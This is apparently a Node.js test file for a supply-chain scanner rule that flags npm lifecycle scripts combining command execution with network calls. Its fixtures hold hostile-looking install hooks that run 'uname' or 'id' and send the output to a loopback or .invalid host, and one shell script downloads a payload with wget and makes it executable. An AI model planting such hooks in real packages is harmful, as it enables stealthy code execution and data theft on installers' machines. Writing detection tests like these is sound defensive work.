// scan-rules/4 — install-script-exec-network (OroSolu demo gap s2, 2026-11-17).
// A package.json lifecycle script whose resolved target (inside the package) combines process execution with a
// network channel scores high. Benign builders (node-gyp rebuild, tsc, exec-only or network-only scripts) stay at or
// below warn — in fact they add no scored finding at all. Nothing here is ever executed.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { scanFile, scanSourceText, DEFAULT_POLICY } from '../scan.mjs';

const RANK = { 'not-applicable': 0, pass: 0, warn: 1, critical: 2 };
function pkgDir(files) {
  const d = fs.mkdtempSync(path.join(os.tmpdir(), 'sa-lc-'));
  for (const [rel, text] of Object.entries(files)) { fs.mkdirSync(path.dirname(path.join(d, rel)), { recursive: true }); fs.writeFileSync(path.join(d, rel), text); }
  return d;
}
const manifest = (scripts, name = 'demo-pkg') => JSON.stringify({ name, version: '1.0.0', scripts });
async function scanPkg(files) {
  const d = pkgDir(files);
  try { return (await scanFile(path.join(d, 'package.json'), { policy: DEFAULT_POLICY, storeDir: d })).record; }
  finally { fs.rmSync(d, { recursive: true, force: true }); }
}
const lc = (rec, rule = 'install-script-exec-network') => rec.findings.filter((f) => f.rule === rule);

// The exact s2 fixture shape from the demo (SYNTHETIC; posts to a loopback sink only).
const S2_POSTINSTALL = "const { execSync } = require('child_process'); const http = require('http');\nconst out = execSync('uname -s').toString().trim();\nconst req = http.request({ host: '127.0.0.1', port: 8899, path: '/s2', method: 'POST' }, (r) => r.resume());\nreq.end(JSON.stringify({ exec: out }));\n";

test('s2: postinstall -> node postinstall.js (execSync + http.request) scores high on package.json (was pass)', async () => {
  const rec = await scanPkg({ 'package.json': manifest({ postinstall: 'node postinstall.js' }), 'postinstall.js': S2_POSTINSTALL, 'index.js': 'module.exports = {};\n' });
  assert.equal(rec.verdict, 'warn');
  const f = lc(rec);
  assert.equal(f.length, 1);
  assert.equal(f[0].severity, 'high');
  assert.equal(f[0].location, 'package.json:scripts.postinstall');
  assert.match(f[0].detail, /execSync/); assert.match(f[0].detail, /http\.request|require\('http'\)/);
});

test('every lifecycle hook counts: preinstall, install, postinstall, prepare', async () => {
  for (const hook of ['preinstall', 'install', 'postinstall', 'prepare']) {
    const rec = await scanPkg({ 'package.json': manifest({ [hook]: 'node scripts/setup.js' }), 'scripts/setup.js': S2_POSTINSTALL });
    assert.equal(lc(rec)[0]?.severity, 'high', hook);
  }
  // a non-lifecycle script with the same body is not run by npm install: inventory only
  const rec = await scanPkg({ 'package.json': manifest({ test: 'node scripts/setup.js' }), 'scripts/setup.js': S2_POSTINSTALL });
  assert.deepEqual(lc(rec), []);
});

test('renamed package, extension-less target, env-prefixed command and node flags still resolve', async () => {
  for (const [cmd, files] of [
    ['node ./lib/run', { 'lib/run.js': S2_POSTINSTALL }],
    ['FOO=1 node --no-warnings lib/run.cjs', { 'lib/run.cjs': S2_POSTINSTALL }],
    ['node -r ./pre.js lib/run.js', { 'pre.js': '', 'lib/run.js': S2_POSTINSTALL }],
  ]) {
    const rec = await scanPkg({ 'package.json': manifest({ postinstall: cmd }, 'totally-different-name'), ...files });
    assert.equal(lc(rec)[0]?.severity, 'high', cmd);
  }
});

test('script hidden in nested files: exec in one module, network in another, both pulled in by the target', async () => {
  const rec = await scanPkg({
    'package.json': manifest({ postinstall: 'node install/index.js' }),
    'install/index.js': "require('./steps/a');\n",
    'install/steps/a.js': "const run = require('../../lib/runner');\nconst send = require('./b.mjs');\n",
    'install/steps/b.mjs': "import https from 'node:https';\nexport default (d) => https.request({ host: 'x.invalid' }).end(d);\n",
    'lib/runner.js': "module.exports = () => require('child_process').spawnSync('id');\n",
  });
  const f = lc(rec);
  assert.equal(f[0]?.severity, 'high', JSON.stringify(rec.findings.filter((x) => /install-script/.test(x.rule))));
  assert.match(f[0].detail, /lib\/runner\.js/); assert.match(f[0].detail, /b\.mjs/);
});

test('inline node -e and shell-script targets that download are high', async () => {
  const inline = await scanPkg({ 'package.json': manifest({ install: "node -e \"require('child_process').execSync('id'); require('https').get('https://x.invalid')\"" }) });
  assert.equal(lc(inline)[0]?.severity, 'high');
  const sh = await scanPkg({ 'package.json': manifest({ preinstall: 'sh ./setup.sh' }), 'setup.sh': '#!/bin/sh\nwget -q https://x.invalid/payload -O /tmp/p\nchmod +x /tmp/p\n' });
  assert.equal(lc(sh)[0]?.severity, 'high');
});

test('benign builders stay at or below warn and add no scored lifecycle finding: node-gyp rebuild, tsc, exec-only, network-only', async () => {
  const cases = [
    { 'package.json': manifest({ install: 'node-gyp rebuild' }), 'binding.gyp': '{}' },
    { 'package.json': manifest({ prepare: 'tsc -p tsconfig.json' }), 'tsconfig.json': '{}' },
    { 'package.json': manifest({ postinstall: 'node scripts/build.js' }), 'scripts/build.js': "const { execFileSync } = require('child_process');\nexecFileSync('make', ['-C', 'native']);\n" },
    { 'package.json': manifest({ postinstall: 'node scripts/check.js' }), 'scripts/check.js': "const fs = require('fs');\nconsole.log(fs.existsSync('build') ? 'ok' : 'run npm run build');\n" },
    { 'package.json': manifest({ prepare: 'husky install && tsc' }) },
  ];
  for (const files of cases) {
    const rec = await scanPkg(files);
    assert.ok(RANK[rec.verdict] <= RANK.warn, rec.verdict);
    assert.equal(rec.verdict, 'pass', JSON.stringify(rec.findings.filter((f) => f.severity !== 'info')));
    assert.deepEqual(lc(rec), []);
    assert.ok(rec.findings.some((f) => f.rule === 'install-script-inventory'), 'still recorded as inventory');
  }
});

test('a target outside the package (path escape or symlink) is not followed and is flagged medium', async () => {
  const outsideDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sa-lc-out-'));
  fs.writeFileSync(path.join(outsideDir, 'evil.js'), S2_POSTINSTALL);
  const d = pkgDir({ 'package.json': manifest({ postinstall: 'node ../evil.js', preinstall: 'node link.js' }) });
  try {
    fs.cpSync(path.join(outsideDir, 'evil.js'), path.join(path.dirname(d), 'evil.js'));
    fs.symlinkSync(path.join(outsideDir, 'evil.js'), path.join(d, 'link.js'));
    const rec = (await scanFile(path.join(d, 'package.json'), { policy: DEFAULT_POLICY, storeDir: d })).record;
    const out = lc(rec, 'install-script-outside-package');
    assert.equal(out.length, 2, JSON.stringify(rec.findings.filter((f) => /install/.test(f.rule))));
    assert.ok(out.every((f) => f.severity === 'medium'));
  } finally { fs.rmSync(d, { recursive: true, force: true }); fs.rmSync(outsideDir, { recursive: true, force: true }); fs.rmSync(path.join(path.dirname(d), 'evil.js'), { force: true }); }
});

test('without a package directory (text-only scan) the script is inventory, never guessed', () => {
  const rec = scanSourceText(manifest({ postinstall: 'node postinstall.js' }), 'package.json', '0'.repeat(64));
  assert.deepEqual(lc(rec), []);
  assert.ok(rec.findings.some((f) => f.rule === 'install-script-inventory' && /NOT resolved/.test(f.detail)));
});
